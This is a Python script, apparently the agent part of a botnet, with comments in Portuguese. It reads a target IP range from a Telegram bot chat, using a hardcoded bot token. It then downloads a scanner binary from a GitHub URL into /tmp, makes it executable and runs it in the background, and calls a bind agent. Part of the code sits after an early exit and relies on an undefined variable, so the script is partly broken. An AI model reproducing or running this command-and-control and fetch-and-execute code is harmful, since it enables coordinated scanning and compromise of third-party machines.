import requests
import os , subprocess

from recv import  agent_bind



token_tg = "9271801568:AAFof0e-uXMtV6SQaHXob1MzVrK3Amp9ZOQ"
url_tg  = f"https://api.telegram.org/bot{token_tg}/getUpdates"

def    bot() :


 #get range ip  url to down and save  range.txt  to scan consume
 

 bot_name  =  subprocess.getoutput('uname -n') 
 print(f'o bot {bot_name} vai pega o range de ip unico no telegram e  apaga esse range de ip do chat')
 print('para que os outros bot nao pegue / e scanei o mesmo range de ip pesando') 
 print('o bot tem que pega sempre pega o range de ip mais recente no chat e depois deleta ou sobrecrever ')
 print('esse range de ip / msg ') 
   

 try:
    r = requests.get(url_tg, params={"offset": -1, "timeout": 10})
    data = r.json()

    if not data.get("ok") or not data.get("result"):
        print("bot no get range ip")
        return None

    upd = data["result"][-1]
    msg = upd.get("message")

    if not msg:
        print("bot not get range ip")
        return None

    url_cidr = {
       
        "text": msg.get("text"),
        "update_id": upd["update_id"],

    }



    print(url_cidr['text'])








 except Exception as e:
    print(e)




bot()




exit(0)















url='https://github.com/atilaadmin/atila/raw/refs/heads/master/scan/scan'

       



scan_byte = requests.get(url, timeout=10, verify=False)
 
sb = open('/tmp/scan', 'wb')
sb.write(scan_byte.content)
sb.close()  #close fd
os.chmod('/tmp/scan', 777)

os.system(f'curl -L -k    -o /tmp/range.txt    {ip_cidr}')

os.system('cd /tmp ; timeout 100  ./scan  &')


  
agent_bind()
 


